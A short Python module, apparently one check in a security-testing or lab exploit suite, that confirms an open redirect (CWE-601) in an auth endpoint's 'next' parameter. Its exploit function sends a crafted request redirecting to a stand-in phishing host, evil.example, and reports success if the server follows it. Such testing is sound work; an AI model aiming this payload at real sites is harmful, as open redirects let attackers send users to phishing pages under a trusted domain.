"""V-13 Open Redirect (CWE-601) — bonus. GET /api/v1/auth/redirect?next= accepts absolute URLs."""

from __future__ import annotations

from urllib.parse import quote

from common import http

VULN_ID = "V-13"
TITLE = "Open Redirect"

TARGET = "https://evil.example/phish"


def exploit(ctx):
    resp = http("GET", ctx.url("/api/v1/auth/redirect?next=" + quote(TARGET, safe="")))
    location = resp.headers.get("location", "")
    if resp.status in (301, 302, 303, 307, 308) and location == TARGET:
        return True, f"HTTP {resp.status} redirect to external host {location}"
    return False, f"HTTP {resp.status} Location={location!r}"
